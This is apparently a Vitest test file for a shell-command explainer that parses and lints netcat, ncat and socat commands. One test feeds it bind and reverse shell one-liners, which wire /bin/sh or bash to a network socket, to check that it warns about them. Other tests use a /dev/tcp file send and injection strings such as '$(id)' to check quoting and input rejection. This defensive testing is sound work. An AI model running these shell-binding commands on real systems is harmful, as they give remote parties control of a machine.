import { describe, expect, it } from 'vitest';
import { explain } from '../src/engine/explain';
import { redact } from '../src/engine/secrets';
import { readSocat } from '../src/engine/socat';
import type { SyntaxNode } from '../src/engine/types';
import { TASKS, netcat, type Task } from '../src/toolbox/netcat';
import sheets from '../data/cheatsheets.json';

const flat = (ns: SyntaxNode[]): SyntaxNode[] => ns.flatMap(n => [n, ...flat(n.children)]);
const said = (s: string) => explain(s, 'bash').diagnostics.map(d => d.message).join('\n');
const text = (s: string, raw: string) => flat(explain(s, 'bash').nodes).filter(n => n.raw === raw).map(n => n.explanation).join(' | ');

describe('netcat', () => {
  it('knows which word is the port', () => {
    expect(text('nc -l 1234', '1234')).toBe('Port to listen on.');
    expect(text('nc -l 127.0.0.1 1234', '127.0.0.1')).toMatch(/Own address/);
    expect(text('nc -U /run/a.sock', '/run/a.sock')).toMatch(/Unix socket/);
    expect(text('nc -zv h 20-30', '20-30')).toMatch(/from 20 to 30/);
  });

  it('finds mistakes', () => {
    for (const [c, m] of [
      ['nc -k h 1', /needs `-l`/], ['nc -lz 1', /do not work together/], ['nc -l -w 3 1', /ignores `-w`/], ['nc -l -x p:1 2', /proxy/i], ['nc -zu h 1', /With UDP/], ['nc h', /port is missing/], ['nc -v', /host to connect to/], ['nc h 70000', /65535/], ['nc h 1 < f', /`-N`/],
      ['nc.traditional -l 1234', /needs `-p`/], ['ncat -z h 1-5', /several ports/], ['ncat h 1 2', /only one port/], ['ncat --chat 1', /only with `-l`/], ['ncat --ssl h 1', /--ssl-verify/], ['ncat --ssl --ssl-trustfile f h 1', /no effect/], ['ncat --proxy p --proxy-auth me:secret h 1', /NCAT_PROXY_AUTH/],
    ] as const) expect(said(c), c).toMatch(m);
    for (const c of ['nc h 1', 'nc -lk 1234', 'nc -zv h 1 2 3-5', 'nc -N h 1 < f', 'echo a | nc h 1', 'nc -l 1 > f', 'nc -lU /tmp/s', 'nc "$HOST" "$PORT"', 'nc -h', 'ncat -lk 1', 'ncat h', 'ncat --ssl-verify h 1', 'nc.traditional -l -p 1']) expect(said(c), c).toBe('');
  });

  it('warns if a shell is connected with the network', () => {
    for (const c of ['nc -l -p 1 -e /bin/sh', 'ncat -l 1 --exec /bin/bash', 'nc -c bash h 1', 'cat /tmp/f | /bin/sh -i 2>&1 | nc -l 1 > /tmp/f', 'socat TCP-LISTEN:1,fork EXEC:/bin/bash', 'socat TCP:h:1 EXEC:"bash -li",pty']) expect(said(c), c).toMatch(/control of the/);
    expect(said("ncat -lk 1 --allow 10.0.0.1 -c 'date'")).toBe('');
    expect(said('ncat -l 1 --allow h -e bash')).toMatch(/full path/);
    expect(explain('nc -l -p 1 -e /bin/sh', 'bash').risks).toContain('system-modification');
  });

  it('explains /dev/tcp of Bash', () => {
    const r = explain('cat f > /dev/tcp/h.org/80', 'bash');
    expect(text('cat f > /dev/tcp/h.org/80', '> /dev/tcp/h.org/80')).toMatch(/TCP connection to port `80` of `h.org`/);
    expect(r.risks).toContain('network');
    expect(r.risks).not.toContain('file-modification');
  });

  it('hides the login of a proxy', () => { expect(redact('ncat --proxy-auth me:hunter22 h 1')).not.toContain('hunter22'); });
});

describe('socat', () => {
  it('splits addresses', () => {
    const a = readSocat('tcp4-listen:80,fork,range=[::1]/128,bind=127.0.0.1');
    expect([a.type, a.ip, a.params[0].raw, a.options.map(o => o.name)]).toEqual(['TCP-LISTEN', '4', '80', ['fork', 'range', 'bind']]);
    expect(readSocat('TCP:[2001:db8::1]:80').params.map(p => p.raw)).toEqual(['[2001:db8::1]', '80']);
    expect(readSocat('EXEC:"a:b, c",pty').params.map(p => p.raw)).toEqual(['"a:b, c"']);
    expect(readSocat('/dev/ttyUSB0,b9600')).toMatchObject({ type: 'GOPEN', params: [{ raw: '/dev/ttyUSB0' }] });
    expect(readSocat('SOCKS5:p:1080:h:80').params.map(p => p.label)).toEqual(['proxy', 'proxy port', 'host', 'port']);
    expect(readSocat('SOCKS5:p:h:80').params.map(p => p.label)).toEqual(['proxy', 'host', 'port']);
    expect(readSocat('TCP:h').wrong).toBe('TCP:<host>:<port>');
    expect(readSocat('NOPE:1').type).toBeUndefined();
  });

  it('explains them, with the command inside', () => {
    expect(text('socat - EXEC:"ls -l",pty', '-l')).toMatch(/Long format/);
    expect(text('socat - TCP:h:80,nope=1', 'nope=1')).toMatch(/does not know/);
    for (const n of flat(explain(`socat 'TCP-LISTEN:1,fork' SYSTEM:'date; ls -a'`, 'bash').nodes)) expect(n.raw).toBe(`socat 'TCP-LISTEN:1,fork' SYSTEM:'date; ls -a'`.slice(n.start, n.end));
  });

  it('finds mistakes', () => {
    for (const [c, m] of [['socat -', /two addresses/], ['socat - TCP:h', /needs the form/], ['socat - TCP:h:99999', /65535/], ['socat TCP-LISTEN:1 TCP:h:2', /Without `fork`/], ['socat - OPENSSL:h:1,verify=0', /does not check/], ['socat OPENSSL-LISTEN:1,fork,cert=c,verify=0 -', /everyone can connect/]] as const) expect(said(c), c).toMatch(m);
    for (const c of ['socat - TCP:h:80', 'socat -V', 'socat TCP-LISTEN:1,reuseaddr -', 'socat TCP-LISTEN:1,fork,bind=127.0.0.1 EXEC:date', 'socat "$A" "$B"']) expect(said(c), c).toBe('');
  });
});

describe('toolbox', () => {
  const all = (task: Task, o = {}) => netcat({ task, host: 'h.org', port: '99', file: 'a.txt', udp: false, ...o });
  it('writes commands that CMDUS can explain without hints', () => {
    for (const task of Object.keys(TASKS) as Task[]) for (const r of all(task)) if (r.code && r.env === 'bash') expect(said(r.code), r.code).toBe('');
    expect(all('listen').map(r => r.code)).toEqual(['nc -l 99', 'nc.traditional -l -p 99', 'ncat -l 99', 'socat TCP-LISTEN:99,reuseaddr -', undefined, undefined]);
    expect(all('connect', { host: '::1' })[3].code).toBe('socat - TCP:[::1]:99');
  });
  it('quotes file names, and refuses unsafe values', () => {
    const r = all('send', { file: "it's; rm x" });
    expect(r[0].code).toBe(`nc -N h.org 99 < 'it'\\''s; rm x'`);
    expect(r[3].code).toBeUndefined();
    for (const host of ['', 'a b', 'a;b', '$(id)', '-e', 'http://a', "a'b"]) expect(() => all('check', { host }), host).toThrow();
    for (const port of ['', '0', '70000', '1;2', '-1']) expect(() => all('listen', { port }), port).toThrow();
    expect(() => all('send', { file: 'a\nb' })).toThrow();
  });
});

it('explains the command inside of timeout and bash -c', () => {
  expect(text("timeout -k 5 3m bash -c 'ls -l && nc -zv h 80'", '-l')).toMatch(/Long format/);
  expect(text("timeout 3 bash -c 'nc -zv h 80'", '80')).not.toBe('');
  expect(said('sh -c "nc -k h 1"')).toMatch(/needs `-l`/);
});

it('has a cheat sheet without warnings', () => {
  let n = 0;
  for (const s of sheets.find(x => x.id === 'netcat')!.sections as { env?: 'powershell'; blocks: { code?: string }[] }[]) for (const b of s.blocks) for (const c of b.code?.split('\n') ?? []) { expect(explain(c, s.env ?? 'bash').diagnostics.map(d => d.message), c).toEqual([]); n++; }
  expect(n).toBeGreaterThan(55);
});

it('stays fast with hostile input', () => {
  const rep = (x: string) => x.repeat(Math.floor(15000 / x.length)), t = performance.now();
  for (const c of [`nc ${rep('-l ')}`, `nc h ${rep('1 ')}`, rep('sh -i |') + 'nc h 1', `socat ${rep('a:')} ${rep('(')}`, `socat - ${rep('a,')}`, `socat - EXEC:${rep('a ')}`]) explain(c, 'bash');
  for (const s of [rep('('), rep(':,'), rep('\\')]) readSocat(s);
  expect(performance.now() - t).toBeLessThan(5000);
}, 20000);
